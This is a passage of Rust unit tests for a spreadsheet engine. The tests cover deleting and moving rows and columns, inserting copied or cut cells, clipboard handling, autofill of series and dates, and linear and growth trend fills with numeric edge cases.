    s.execute("home.deleteRows", json!({"rows": list})).unwrap();
    let separate_time = t.elapsed();

    let kept: Vec<u32> = (0..rows).filter(|&r| !deleted(r)).collect();
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert_eq!(sh.used_range().unwrap().end.row as usize, kept.len() - 1);
    for (i, r) in kept.iter().enumerate() {
        assert_eq!(sh.value(CellRef::new(i as u32, 0)), Value::Number(*r as f64));
        assert_eq!(sh.value(CellRef::new(i as u32, 2)), Value::Number((*r + 200_000) as f64));
    }
    assert_eq!(s.execute("cell.get", json!({"cell": "E1"})).unwrap()["formula"], format!("=SUM(A1:A{})", kept.len()));
    // B25 loses rows 2, 12 and 22 above it; the formula itself moves from E3 to E2.
    assert_eq!(s.execute("cell.get", json!({"cell": "E2"})).unwrap()["formula"], "=B22");
    assert!(
        separate_time < block_time * 20 + std::time::Duration::from_millis(500),
        "separate rows took {separate_time:?}, one block took {block_time:?}"
    );
}

#[test]
fn deleting_many_separate_columns_matches_per_area_result() {
    let mut s = s();
    let values: Vec<serde_json::Value> = (0..50).map(|r| json!((0..40).map(|c| r * 100 + c).collect::<Vec<_>>())).collect();
    s.execute("range.setValues", json!({"range": "A1", "values": values})).unwrap();
    s.execute("cell.set", json!({"cell": "A60", "input": "=SUM(A1:AN1)+H2"})).unwrap();
    // Columns B, E, H (refs) and F:G.
    s.execute("home.deleteColumns", json!({"cols": "B:B,E:E,H:H,F:G"})).unwrap();
    let kept: Vec<u32> = (0..40).filter(|c| ![1, 4, 5, 6, 7].contains(c)).collect();
    for r in 0..50u32 {
        for (i, c) in kept.iter().enumerate() {
            assert_eq!(s.doc().unwrap().wb.active().unwrap().value(CellRef::new(r, i as u32)), Value::Number((r * 100 + c) as f64));
        }
    }
    assert_eq!(s.execute("cell.get", json!({"cell": "A60"})).unwrap()["formula"], "=SUM(A1:AI1)+#REF!");
}

#[test]
fn move_columns_reorders_without_overwriting_and_undoes_once() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2, 3, 4, 5, 6, 7, 8]]})).unwrap();
    s.execute("cell.set", json!({"cell": "H2", "input": "=B1+D1"})).unwrap();
    s.execute("cell.set", json!({"cell": "H3", "input": "=SUM(B:B)"})).unwrap();
    s.execute("home.columnWidth", json!({"cols": "B:B", "width": 101})).unwrap();
    s.execute("home.columnWidth", json!({"cols": "C:C", "width": 102})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    s.doc_mut().unwrap().undo.clear();

    let result = s.execute("sheet.moveColumns", json!({"cols": "B:C", "before": 4})).unwrap();
    assert_eq!(result["cols"], "C:D");
    assert_eq!(
        (0..8).map(|col| v(&s, &CellRef::new(0, col).a1())).collect::<Vec<_>>(),
        vec![
            Value::Number(1.0),
            Value::Number(4.0),
            Value::Number(2.0),
            Value::Number(3.0),
            Value::Number(5.0),
            Value::Number(6.0),
            Value::Number(7.0),
            Value::Number(8.0),
        ]
    );
    assert_eq!(s.execute("cell.get", json!({"cell": "H2"})).unwrap()["formula"], "=C1+B1");
    assert_eq!(s.execute("cell.get", json!({"cell": "H3"})).unwrap()["formula"], "=SUM(C:C)");
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!(sh.col_width(2), 101.0);
    assert_eq!(sh.col_width(3), 102.0);
    assert_eq!(s.doc().unwrap().selection.current().a1(), "C:D");
    assert_eq!(s.doc().unwrap().undo.len(), 1);

    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(*s.doc().unwrap().wb, *before);
}

#[test]
fn move_columns_can_reorder_left_and_ignores_drops_inside_the_selection() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["A", "B", "C", "D", "E"]]})).unwrap();
    s.execute("sheet.moveColumns", json!({"cols": "D:E", "before": 1})).unwrap();
    assert_eq!(
        (0..5).map(|col| v(&s, &CellRef::new(0, col).a1())).collect::<Vec<_>>(),
        vec!["A".into(), "D".into(), "E".into(), "B".into(), "C".into()]
    );
    let undo = s.doc().unwrap().undo.len();
    s.execute("sheet.moveColumns", json!({"cols": "B:C", "before": 2})).unwrap();
    assert_eq!(s.doc().unwrap().undo.len(), undo);
}

#[test]
fn insert_copied_cells_inserts_rows_columns_and_blocks() {
    // Issue #21: Insert Copied Cells.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [3], [4], [5]]})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "=A2*10"})).unwrap();
    s.execute("edit.copy", json!({"range": "2:2"})).unwrap();
    s.execute("selection.set", json!({"range": "C4"})).unwrap();
    s.execute("home.insertCopiedCells", json!({})).unwrap();
    assert_eq!(v(&s, "A4"), Value::Number(2.0));
    assert_eq!(v(&s, "B4"), Value::Number(20.0), "the formula follows its new row");
    assert_eq!(v(&s, "A5"), Value::Number(4.0));
    assert_eq!(v(&s, "A6"), Value::Number(5.0));
    assert_eq!(s.doc().unwrap().selection.current(), gridcraft_core::RangeRef::rows(3, 3));
    // One undo step puts everything back.
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "A4"), Value::Number(4.0));
    assert_eq!(v(&s, "A6"), Value::Empty);
    // Whole columns.
    s.execute("edit.copy", json!({"range": "A:A"})).unwrap();
    s.execute("home.insertCopiedCells", json!({"at": "A1"})).unwrap();
    assert_eq!(v(&s, "A3"), Value::Number(3.0));
    assert_eq!(v(&s, "B3"), Value::Number(3.0));
    assert_eq!(v(&s, "C2"), Value::Number(20.0), "the old column B moved right");
    // A block shifts cells right.
    s.execute("cell.set", json!({"cell": "F1", "input": "x"})).unwrap();
    s.execute("cell.set", json!({"cell": "G1", "input": "y"})).unwrap();
    s.execute("edit.copy", json!({"range": "F1"})).unwrap();
    s.execute("home.insertCopiedCells", json!({"at": "G1", "shift": "right"})).unwrap();
    assert_eq!(v(&s, "G1"), Value::from("x"));
    assert_eq!(v(&s, "H1"), Value::from("y"));
    assert!(s.clipboard.is_none(), "inserting ends copy mode");
    s.execute("edit.copy", json!({"range": "F1"})).unwrap();
    assert!(s.execute("home.insertCopiedCells", json!({"shift": "up"})).is_err());
}

#[test]
fn insert_cut_cells_moves_whole_rows() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [3], [4], [5]]})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=A5"})).unwrap();
    // Up: row 5 goes above row 2.
    s.execute("edit.cut", json!({"range": "5:5"})).unwrap();
    s.execute("home.insertCopiedCells", json!({"at": "A2"})).unwrap();
    let col: Vec<Value> = (1..=6).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, [1.0, 5.0, 2.0, 3.0, 4.0].map(Value::Number).into_iter().chain([Value::Empty]).collect::<Vec<_>>());
    assert_eq!(v(&s, "C1"), Value::Number(5.0), "references follow the moved cells");
    assert!(s.clipboard.is_none());
    // Down: row 1 goes above row 4.
    s.execute("edit.cut", json!({"range": "1:1"})).unwrap();
    s.execute("home.insertCopiedCells", json!({"at": "A4"})).unwrap();
    let col: Vec<Value> = (1..=5).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, [5.0, 2.0, 1.0, 3.0, 4.0].map(Value::Number).to_vec());
    assert_eq!(s.doc().unwrap().selection.current(), gridcraft_core::RangeRef::rows(2, 2));
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(1.0));
    // Inside itself, and a cut block, are refused without changing anything.
    s.execute("edit.cut", json!({"range": "2:4"})).unwrap();
    assert!(s.execute("home.insertCopiedCells", json!({"at": "A3"})).is_err());
    s.execute("edit.cut", json!({"range": "A1:A2"})).unwrap();
    assert!(s.execute("home.insertCopiedCells", json!({"at": "B5"})).is_err());
    assert_eq!(v(&s, "A1"), Value::Number(1.0));
    assert_eq!(v(&s, "B5"), Value::Empty);
}

#[test]
fn inserting_or_deleting_cells_cancels_copy_mode() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [3]]})).unwrap();
    s.execute("edit.cut", json!({"range": "3:3"})).unwrap();
    s.execute("home.insertRows", json!({"rows": "3:3"})).unwrap();
    assert!(s.clipboard.is_none());
    // The cut data is now in row 4; a paste must not move the new blank row 3 instead.
    assert!(s.execute("edit.paste", json!({"at": "A10"})).is_err());
    assert_eq!(v(&s, "A4"), Value::Number(3.0));
    s.execute("edit.copy", json!({"range": "A:A"})).unwrap();
    s.execute("home.deleteColumns", json!({"cols": "B:B"})).unwrap();
    assert!(s.clipboard.is_none());
    s.execute("edit.copy", json!({"range": "A1"})).unwrap();
    s.execute("home.insertCells", json!({"range": "A1", "shift": "down"})).unwrap();
    assert!(s.clipboard.is_none());
    s.execute("edit.copy", json!({"range": "A2"})).unwrap();
    s.execute("home.deleteCells", json!({"range": "A1", "shift": "up"})).unwrap();
    assert!(s.clipboard.is_none());
}

#[test]
fn fill_series() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [3]]})).unwrap();
    s.execute("edit.autoFill", json!({"source": "A1:A2", "target": "A1:A6"})).unwrap();
    assert_eq!(v(&s, "A6"), Value::Number(11.0));
    s.execute("cell.set", json!({"cell": "B1", "input": "Mon"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "B1", "target": "B1:B3"})).unwrap();
    assert_eq!(v(&s, "B3"), Value::from("Wed"));
    s.execute("cell.set", json!({"cell": "C1", "input": "Item 9"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "C1", "target": "C1:C2"})).unwrap();
    assert_eq!(v(&s, "C2"), Value::from("Item 10"));
}

#[test]
fn ctrl_drag_fill_swaps_copy_and_series() {
    // Issue #264: Ctrl+drag fills a lone number as a series, and copies what a plain drag extends.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "7"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "A1", "target": "A1:A4"})).unwrap();
    assert_eq!(v(&s, "A4"), Value::Number(7.0), "a plain drag copies a lone number");
    s.execute("edit.autoFill", json!({"source": "A1", "target": "A1:A4", "mode": "alternate"})).unwrap();
    assert_eq!(v(&s, "A2"), Value::Number(8.0));
    assert_eq!(v(&s, "A4"), Value::Number(10.0));
    // Upward too.
    s.execute("cell.set", json!({"cell": "B5", "input": "7"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "B5", "target": "B3:B5", "mode": "alternate"})).unwrap();
    assert_eq!(v(&s, "B3"), Value::Number(5.0));
    // A two-number series, a list entry and text with a number are copied.
    s.execute("range.setValues", json!({"range": "C1", "values": [[1], [3]]})).unwrap();
    s.execute("edit.autoFill", json!({"source": "C1:C2", "target": "C1:C4", "mode": "alternate"})).unwrap();
    assert_eq!(v(&s, "C3"), Value::Number(1.0));
    assert_eq!(v(&s, "C4"), Value::Number(3.0));
    s.execute("cell.set", json!({"cell": "D1", "input": "Mon"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "D1", "target": "D1:D3", "mode": "alternate"})).unwrap();
    assert_eq!(v(&s, "D3"), Value::from("Mon"));
    s.execute("cell.set", json!({"cell": "E1", "input": "Item 9"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "E1", "target": "E1:E2", "mode": "alternate"})).unwrap();
    assert_eq!(v(&s, "E2"), Value::from("Item 9"));
    // Plain text copies either way; an empty source clears.
    s.execute("cell.set", json!({"cell": "F1", "input": "abc"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "F1", "target": "F1:F2", "mode": "alternate"})).unwrap();
    assert_eq!(v(&s, "F2"), Value::from("abc"));
    s.execute("edit.autoFill", json!({"source": "G1", "target": "G1:G3", "mode": "alternate"})).unwrap();
    assert_eq!(v(&s, "G3"), Value::Empty);
}

#[test]
fn fill_series_from_the_right_drag_menu_counts_a_lone_number() {
    // Excel's right-drag Fill Series: a lone number counts up, everything else extends as a plain drag.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "7"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "A1", "target": "A1:A3", "mode": "extend"})).unwrap();
    assert_eq!([v(&s, "A2"), v(&s, "A3")], [Value::Number(8.0), Value::Number(9.0)]);
    s.execute("range.setValues", json!({"range": "B1", "values": [[1], [3]]})).unwrap();
    s.execute("edit.autoFill", json!({"source": "B1:B2", "target": "B1:B4", "mode": "extend"})).unwrap();
    assert_eq!([v(&s, "B3"), v(&s, "B4")], [Value::Number(5.0), Value::Number(7.0)]);
    s.execute("cell.set", json!({"cell": "C1", "input": "Item 9"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "C1", "target": "C1:C2", "mode": "extend"})).unwrap();
    assert_eq!(v(&s, "C2"), Value::from("Item 10"));
    // A source with no common pattern continues each cell's own series, as a plain drag does.
    s.execute("range.setValues", json!({"range": "D1", "values": [["Product 1"], ["On backorder"]]})).unwrap();
    s.execute("edit.autoFill", json!({"source": "D1:D2", "target": "D1:D4", "mode": "extend"})).unwrap();
    assert_eq!([v(&s, "D3"), v(&s, "D4")], [Value::from("Product 2"), Value::from("On backorder")]);
}

#[test]
fn fill_without_formatting_extends_the_series_and_keeps_the_target_formats() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [null], [9]]})).unwrap();
    s.execute("home.bold", json!({"range": "A1:A2", "on": true})).unwrap();
    s.execute("home.italic", json!({"range": "A4", "on": true})).unwrap();
    s.execute("edit.autoFill", json!({"source": "A1:A2", "target": "A1:A4", "mode": "values"})).unwrap();
    assert_eq!([v(&s, "A3"), v(&s, "A4")], [Value::Number(3.0), Value::Number(4.0)]);
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    let a4 = d.wb.styles.get(sh.style_id(CellRef::parse("A4").unwrap()));
    assert!(a4.font.italic && !a4.font.bold, "A4 keeps its own formats");
    assert!(!d.wb.styles.get(sh.style_id(CellRef::parse("A3").unwrap())).font.bold);
    s.execute("range.setValues", json!({"range": "B1", "values": [["Product 1"], ["On backorder"]]})).unwrap();
    s.execute("edit.autoFill", json!({"source": "B1:B2", "target": "B1:B4", "mode": "values"})).unwrap();
    assert_eq!([v(&s, "B3"), v(&s, "B4")], [Value::from("Product 2"), Value::from("On backorder")]);
}

#[test]
fn fill_days_weekdays_months_and_years_step_a_date_by_that_unit() {
    let mut s = s();
    let serials = |s: &Session, cells: &[&str]| cells.iter().map(|c| v(s, c)).collect::<Vec<_>>();
    let n = |xs: &[f64]| xs.iter().map(|x| Value::Number(*x)).collect::<Vec<_>>();
    // Friday 1/30/2026 is serial 46052.
    s.execute("cell.set", json!({"cell": "A1", "input": "1/30/2026"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(46052.0), "setup: a date");
    s.execute("edit.autoFill", json!({"source": "A1", "target": "A1:A4", "mode": "days"})).unwrap();
    assert_eq!(serials(&s, &["A2", "A3", "A4"]), n(&[46053.0, 46054.0, 46055.0]));
    // Fill Weekdays skips Saturday 1/31 and Sunday 2/1.
    s.execute("edit.autoFill", json!({"source": "A1", "target": "A1:A4", "mode": "weekdays"})).unwrap();
    assert_eq!(serials(&s, &["A2", "A3", "A4"]), n(&[46055.0, 46056.0, 46057.0]));
    // From Saturday 1/31, the first weekday is Monday 2/2.
    s.execute("cell.set", json!({"cell": "B1", "input": "1/31/2026"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "B1", "target": "B1:B3", "mode": "weekdays"})).unwrap();
    assert_eq!(serials(&s, &["B2", "B3"]), n(&[46055.0, 46056.0]));
    // Fill Months keeps the day, clamped to the month's last day: Feb 28, Mar 31, Apr 30.
    s.execute("edit.autoFill", json!({"source": "B1", "target": "B1:B4", "mode": "months"})).unwrap();
    assert_eq!(serials(&s, &["B2", "B3", "B4"]), n(&[46081.0, 46112.0, 46142.0]));
    s.execute("edit.autoFill", json!({"source": "B1", "target": "B1:B3", "mode": "years"})).unwrap();
    assert_eq!(serials(&s, &["B2", "B3"]), n(&[46418.0, 46783.0]));
    // Two dates step by their difference in the unit: 1/15 and 3/15 by two months.
    s.execute("cell.set", json!({"cell": "C1", "input": "1/15/2026"})).unwrap();
    s.execute("cell.set", json!({"cell": "C2", "input": "3/15/2026"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "C1:C2", "target": "C1:C4", "mode": "months"})).unwrap();
    assert_eq!(serials(&s, &["C3", "C4"]), n(&[46157.0, 46218.0]));
    // Monday 2/2 and Wednesday 2/4 step by two weekdays: Friday 2/6, Tuesday 2/10.
    s.execute("cell.set", json!({"cell": "D1", "input": "2/2/2026"})).unwrap();
    s.execute("cell.set", json!({"cell": "D2", "input": "2/4/2026"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "D1:D2", "target": "D1:D4", "mode": "weekdays"})).unwrap();
    assert_eq!(serials(&s, &["D3", "D4"]), n(&[46059.0, 46063.0]));
    // Upward from Monday 2/2: Friday 1/30, Thursday 1/29.
    s.execute("cell.set", json!({"cell": "E5", "input": "2/2/2026"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "E5", "target": "E3:E5", "mode": "weekdays"})).unwrap();
    assert_eq!(serials(&s, &["E4", "E3"]), n(&[46052.0, 46051.0]));
    // A number that isn't a date fills as a plain drag does: a lone number copies.
    s.execute("cell.set", json!({"cell": "F1", "input": "7"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "F1", "target": "F1:F2", "mode": "days"})).unwrap();
    assert_eq!(v(&s, "F2"), Value::Number(7.0));
    // An upper-case date format is a date: 1/31/2026 as YYYY-MM-DD fills by months.
    s.execute("cell.set", json!({"cell": "G1", "input": "1/31/2026"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "G1", "code": "YYYY-MM-DD"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "G1", "target": "G1:G2", "mode": "months"})).unwrap();
    assert_eq!(v(&s, "G2"), Value::Number(46081.0));
    // A date with a time keeps the time: Fill Months and Fill Weekdays, a plain drag of two dates
    // a month apart, and the Series dialog by months.
    s.execute("cell.set", json!({"cell": "H1", "input": "1/31/2026 12:00"})).unwrap();
    assert_eq!(v(&s, "H1"), Value::Number(46053.5), "setup: a date and time");
    s.execute("edit.autoFill", json!({"source": "H1", "target": "H1:H2", "mode": "months"})).unwrap();
    assert_eq!(v(&s, "H2"), Value::Number(46081.5));
    s.execute("edit.autoFill", json!({"source": "H1", "target": "H1:H2", "mode": "weekdays"})).unwrap();
    assert_eq!(v(&s, "H2"), Value::Number(46055.5));
    s.execute("cell.set", json!({"cell": "I1", "input": "1/15/2026 6:00"})).unwrap();
    s.execute("cell.set", json!({"cell": "I2", "input": "2/15/2026 6:00"})).unwrap();
    s.execute("edit.autoFill", json!({"source": "I1:I2", "target": "I1:I3"})).unwrap();
    assert_eq!(v(&s, "I3"), Value::Number(46096.25));
    s.execute("cell.set", json!({"cell": "J1", "input": "1/31/2026 12:00"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "J1:J2", "type": "date", "dateUnit": "month"})).unwrap();
    assert_eq!(v(&s, "J2"), Value::Number(46081.5));
}

#[test]
fn linear_and_growth_trend_continue_the_fitted_line_or_curve() {
    let mut s = s();
    let nums = |s: &Session, cells: &[&str]| cells.iter().map(|c| v(s, c)).collect::<Vec<_>>();
    let n = |xs: &[f64]| xs.iter().map(|x| Value::Number(*x)).collect::<Vec<_>>();
    let fill =
        |s: &mut Session, src: &str, target: &str, mode: &str| s.execute("edit.autoFill", json!({"source": src, "target": target, "mode": mode}));
    // The examples on Excel's "Project values in a series" page: 1, 2 and 1, 3 for both trends, 2, 3
    // for Growth Trend and 100, 95 for Linear Trend. 2, 3 gives 4, 5, 6 by Linear Trend.
    for (col, start, linear, growth) in [
        ("A", [1.0, 2.0], [3.0, 4.0, 5.0], [4.0, 8.0, 16.0]),
        ("B", [1.0, 3.0], [5.0, 7.0, 9.0], [9.0, 27.0, 81.0]),
        ("C", [2.0, 3.0], [4.0, 5.0, 6.0], [4.5, 6.75, 10.125]),
    ] {
        s.execute("range.setValues", json!({"range": format!("{col}1"), "values": [[start[0]], [start[1]]]})).unwrap();
        let (src, target) = (format!("{col}1:{col}2"), format!("{col}1:{col}5"));
        let cells: Vec<String> = (3..=5).map(|r| format!("{col}{r}")).collect();
        let cells: Vec<&str> = cells.iter().map(String::as_str).collect();
        fill(&mut s, &src, &target, "linearTrend").unwrap();
        assert_eq!(nums(&s, &cells), n(&linear), "Linear Trend from {start:?}");
        fill(&mut s, &src, &target, "growthTrend").unwrap();
        assert_eq!(nums(&s, &cells), n(&growth), "Growth Trend from {start:?}");
    }
    s.execute("range.setValues", json!({"range": "F1", "values": [[100], [95]]})).unwrap();
    fill(&mut s, "F1:F2", "F1:F4", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["F3", "F4"]), n(&[90.0, 85.0]));
    // Three numbers: the targets follow the best fit and the source keeps its values. 1, 3, 4 fit
    // y = 1.5x + 7/6; 1, 2, 8 fit y = 0.8909·2.8284^x.
    s.execute("range.setValues", json!({"range": "D1", "values": [[1, 1], [3, 2], [4, 8]]})).unwrap();
    fill(&mut s, "D1:D3", "D1:D5", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["D1", "D2", "D3", "D4", "D5"]), n(&[1.0, 3.0, 4.0, 5.66666666666667, 7.16666666666667]));
    fill(&mut s, "E1:E3", "E1:E4", "growthTrend").unwrap();
    assert_eq!(nums(&s, &["E1", "E2", "E3", "E4"]), n(&[1.0, 2.0, 8.0, 20.158736798318]));
    // Upward and leftward the trend continues backward: 1, 2 gives 0 and -1, or 0.5 and 0.25.
    s.execute("range.setValues", json!({"range": "G3", "values": [[1], [2]]})).unwrap();
    fill(&mut s, "G3:G4", "G1:G4", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["G2", "G1"]), n(&[0.0, -1.0]));
    s.execute("range.setValues", json!({"range": "J1", "values": [[1, 2]]})).unwrap();
    fill(&mut s, "J1:K1", "H1:K1", "growthTrend").unwrap();
    assert_eq!(nums(&s, &["I1", "H1"]), n(&[0.5, 0.25]));
    // Negative numbers grow away from zero: -2, -4 gives -8.
    s.execute("range.setValues", json!({"range": "L1", "values": [[-2], [-4]]})).unwrap();
    fill(&mut s, "L1:L2", "L1:L3", "growthTrend").unwrap();
    assert_eq!(v(&s, "L3"), Value::Number(-8.0));
    // A tiny start with a huge factor still reaches 1e300 without overflowing on the way.
    s.execute("range.setValues", json!({"range": "S1", "values": [[1e-200], [1e-100]]})).unwrap();
    fill(&mut s, "S1:S2", "S1:S6", "growthTrend").unwrap();
    let Value::Number(s6) = v(&s, "S6") else { panic!("S6 is {:?}", v(&s, "S6")) };
    assert!((s6 / 1e300 - 1.0).abs() < 1e-9, "S6 = {s6}");
    // Numbers near the largest double continue their line without a sum overflowing: two equal
    // numbers repeat, and 1e308 four times then 0 fit a step of -2e307 and continue at 2e307.
    s.execute("range.setValues", json!({"range": "T1", "values": [[1e308, 1e308], [1e308, 1e308], [0, 1e308], [0, 1e308], [0, 0]]})).unwrap();
    fill(&mut s, "T1:T2", "T1:T3", "linearTrend").unwrap();
    fill(&mut s, "U1:U5", "U1:U6", "linearTrend").unwrap();
    for (cell, want) in [("T3", 1e308), ("U6", 2e307)] {
        let Value::Number(got) = v(&s, cell) else { panic!("{cell} is {:?}", v(&s, cell)) };
        assert!((got / want - 1.0).abs() < 1e-9, "{cell} = {got}");
    }
    // A lone number repeats, and dates a month apart step by their days, not by months.
    s.execute("cell.set", json!({"cell": "M1", "input": "7"})).unwrap();
    fill(&mut s, "M1", "M1:M2", "linearTrend").unwrap();
    assert_eq!(v(&s, "M2"), Value::Number(7.0));
    // It repeats unchanged, with every digit and at any size, by either trend.
    s.execute("range.setValues", json!({"range": "V1", "values": [[1e308, 0.12345678901234567]]})).unwrap();
    fill(&mut s, "V1", "V1:V3", "growthTrend").unwrap();
    fill(&mut s, "W1", "W1:W3", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["V2", "V3", "W2", "W3"]), n(&[1e308, 1e308, 0.12345678901234567, 0.12345678901234567]));
    // The smallest double three times repeats rather than averaging to zero.
    let tiny = f64::from_bits(1);
    s.execute("range.setValues", json!({"range": "X1", "values": [[tiny], [tiny], [tiny]]})).unwrap();
    fill(&mut s, "X1:X3", "X1:X4", "linearTrend").unwrap();
    assert_eq!(v(&s, "X4"), Value::Number(tiny));
    // The two smallest doubles continue their step: 1 and 2 times the smallest give 3 and 4 times it.
    s.execute("range.setValues", json!({"range": "AD1", "values": [[tiny], [f64::from_bits(2)]]})).unwrap();
    fill(&mut s, "AD1:AD2", "AD1:AD4", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["AD3", "AD4"]), n(&[f64::from_bits(3), f64::from_bits(4)]));
    // Huge numbers three times repeat exactly: the largest double, and one with 14 digits.
    let (big, big14) = (f64::MAX, 1.7976931348623e308);
    s.execute("range.setValues", json!({"range": "Y1", "values": [[big, big14], [big, big14], [big, big14]]})).unwrap();
    fill(&mut s, "Y1:Z3", "Y1:Z4", "linearTrend").unwrap();
    assert_eq!(nums(&s, &["Y4", "Z4"]), n(&[big, big14]));
    // Growth Trend repeats the same number exactly too, huge, tiny or below zero.
    s.execute("range.setValues", json!({"range": "AA1", "values": [[1e300, 1e-300, -0.3], [1e300, 1e-300, -0.3]]})).unwrap();
    fill(&mut s, "AA1:AC2", "AA1:AC4", "growthTrend").unwrap();
    assert_eq!(nums(&s, &["AA4", "AB4", "AC4"]), n(&[1e300, 1e-300, -0.3]));
    s.execute("cell.set", json!({"cell": "N1", "input": "1/15/2026"})).unwrap();
    s.execute("cell.set", json!({"cell": "N2", "input": "2/15/2026"})).unwrap();
    fill(&mut s, "N1:N2", "N1:N3", "linearTrend").unwrap();
    assert_eq!(v(&s, "N3"), Value::Number(46099.0), "2/15/2026 plus 31 days");
    // Text or an empty cell in the source, and zero or mixed signs for Growth Trend, are refused
    // and fill nothing.
    s.execute("range.setValues", json!({"range": "O1", "values": [[1, 1, 0], ["x", -2, 2]]})).unwrap();
    assert!(fill(&mut s, "O1:O2", "O1:O3", "linearTrend").is_err());
    assert!(fill(&mut s, "P1:P2", "P1:P3", "growthTrend").is_err());
    assert!(fill(&mut s, "Q1:Q2", "Q1:Q3", "growthTrend").is_err());
    assert!(fill(&mut s, "R1:R2", "R1:R3", "linearTrend").is_err());
    assert_eq!(nums(&s, &["O3", "P3", "Q3", "R3"]), [Value::Empty, Value::Empty, Value::Empty, Value::Empty]);
    fill(&mut s, "P1:P2", "P1:P3", "linearTrend").unwrap();
    assert_eq!(v(&s, "P3"), Value::Number(-5.0));
}

#[test]
fn trend_fills_are_offered_for_numbers_only() {
    let mut s = s();
    let offered = |s: &Session, src: &str, target: &str, growth: bool| {
        let r = |a: &str| gridcraft_core::RangeRef::parse(a).unwrap();
        crate::fill::trend_applies(&s.doc().unwrap().wb, 0, r(src), r(target), growth)
    };
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, -1, 1], [2, -3, "x"]]})).unwrap();
    s.execute("cell.set", json!({"cell": "D1", "input": "=A1"})).unwrap();
    s.execute("cell.set", json!({"cell": "D2", "input": "5"})).unwrap();
    assert!(offered(&s, "A1:A2", "A1:A5", false) && offered(&s, "A1:A2", "A1:A5", true));
    // Down A1:B2, each column keeps one sign; across it, row 1 holds 1 and -1.
    assert!(offered(&s, "A1:B2", "A1:B5", true));
    assert!(offered(&s, "A1:B2", "A1:E2", false) && !offered(&s, "A1:B2", "A1:E2", true));
    let r = |a: &str| gridcraft_core::RangeRef::parse(a).unwrap();
    assert_eq!(crate::fill::trends_that_apply(&s.doc().unwrap().wb, 0, r("A1:B2"), r("A1:E2")), (true, false));
    assert_eq!(crate::fill::trends_that_apply(&s.doc().unwrap().wb, 0, r("A1:B2"), r("A1:B5")), (true, true));
    assert!(!offered(&s, "C1:C2", "C1:C4", false), "text");
    assert!(!offered(&s, "D1:D2", "D1:D4", false), "a formula");
    assert!(!offered(&s, "E1:E2", "E1:E4", false), "empty cells");
    // A fill `edit.autoFill` refuses is not offered: five columns down to the last row is more than
    // MAX_FILL_CELLS cells, and a target that doesn't hold the source in a corner.
    s.execute("range.setValues", json!({"range": "F1", "values": [[1, 2, 3, 4, 5], [2, 4, 6, 8, 10]]})).unwrap();
    assert!(offered(&s, "F1:J2", "F1:J1000", false) && offered(&s, "F1:J2", "F1:J1000", true));
    assert!(!offered(&s, "F1:J2", "F1:J1048576", false) && !offered(&s, "F1:J2", "F1:J1048576", true), "too large");
    assert!(!offered(&s, "F1:J2", "F2:J5", false), "source outside the target");
}

#[test]
fn trend_fills_fit_each_lane_of_a_two_dimensional_source() {
    let mut s = s();
    let nums = |s: &Session, cells: &[&str]| cells.iter().map(|c| v(s, c)).collect::<Vec<_>>();
    let n = |xs: &[f64]| xs.iter().map(|x| Value::Number(*x)).collect::<Vec<_>>();
    let fill =
        |s: &mut Session, src: &str, target: &str, mode: &str| s.execute("edit.autoFill", json!({"source": src, "target": target, "mode": mode}));
    // Down: column A holds 1, 2 and column B 10, 20, and one command fits each column on its own.
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 10], [2, 20]]})).unwrap();
    let down = ["A3", "A4", "A5", "B3", "B4", "B5"];
    fill(&mut s, "A1:B2", "A1:B5", "linearTrend").unwrap();
    assert_eq!(nums(&s, &down), n(&[3.0, 4.0, 5.0, 30.0, 40.0, 50.0]));
    fill(&mut s, "A1:B2", "A1:B5", "growthTrend").unwrap();
    assert_eq!(nums(&s, &down), n(&[4.0, 8.0, 16.0, 40.0, 80.0, 160.0]));
    // Across: row 1 holds 1, 10 and row 2 holds 2, 20, and each row is fitted on its own.
    s.execute("range.setValues", json!({"range": "H1", "values": [[1, 10], [2, 20]]})).unwrap();
    let across = ["J1", "K1", "L1", "J2", "K2", "L2"];
